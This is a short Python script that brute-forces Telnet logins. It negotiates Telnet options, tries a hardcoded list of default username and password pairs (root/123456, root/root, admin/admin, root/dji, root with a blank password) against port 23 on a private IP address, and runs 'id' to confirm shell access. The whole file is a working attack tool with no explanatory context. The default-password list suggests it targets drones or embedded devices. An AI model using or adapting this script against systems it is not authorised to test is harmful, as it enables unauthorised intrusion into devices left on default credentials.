import socket
import time

IAC, DONT, DO, WONT, WILL = 255, 254, 253, 252, 251


def negotiate(sock, data):
    out = bytearray()
    i = 0
    while i < len(data):
        b = data[i]
        if b == IAC and i + 1 < len(data):
            cmd = data[i + 1]
            if cmd in (DO, DONT) and i + 2 < len(data):
                sock.sendall(bytes([IAC, WONT, data[i + 2]]))
                i += 3
                continue
            if cmd in (WILL, WONT) and i + 2 < len(data):
                sock.sendall(bytes([IAC, DONT, data[i + 2]]))
                i += 3
                continue
            i += 2
            continue
        out.append(b)
        i += 1
    return bytes(out)


def try_login(user, pw, host='192.168.1.2', port=23):
    s = socket.socket()
    s.settimeout(5)
    s.connect((host, port))
    time.sleep(0.6)
    buf = b''
    try:
        buf += negotiate(s, s.recv(2048))
    except Exception:
        pass
    s.sendall(user.encode() + b'\r\n')
    time.sleep(0.8)
    try:
        buf += negotiate(s, s.recv(2048))
    except Exception:
        pass
    s.sendall(pw.encode() + b'\r\n')
    time.sleep(1.2)
    try:
        buf += negotiate(s, s.recv(4096))
    except Exception:
        pass
    s.sendall(b'id\r\n')
    time.sleep(0.8)
    try:
        buf += negotiate(s, s.recv(4096))
    except Exception:
        pass
    s.close()
    return buf


for u, p in [('root', '123456'), ('root', 'root'), ('admin', 'admin'),
             ('root', 'dji'), ('root', '')]:
    try:
        out = try_login(u, p)
        print(u, repr(p), '->', out[:300])
    except Exception as exc:
        print(u, repr(p), 'ERR', exc)
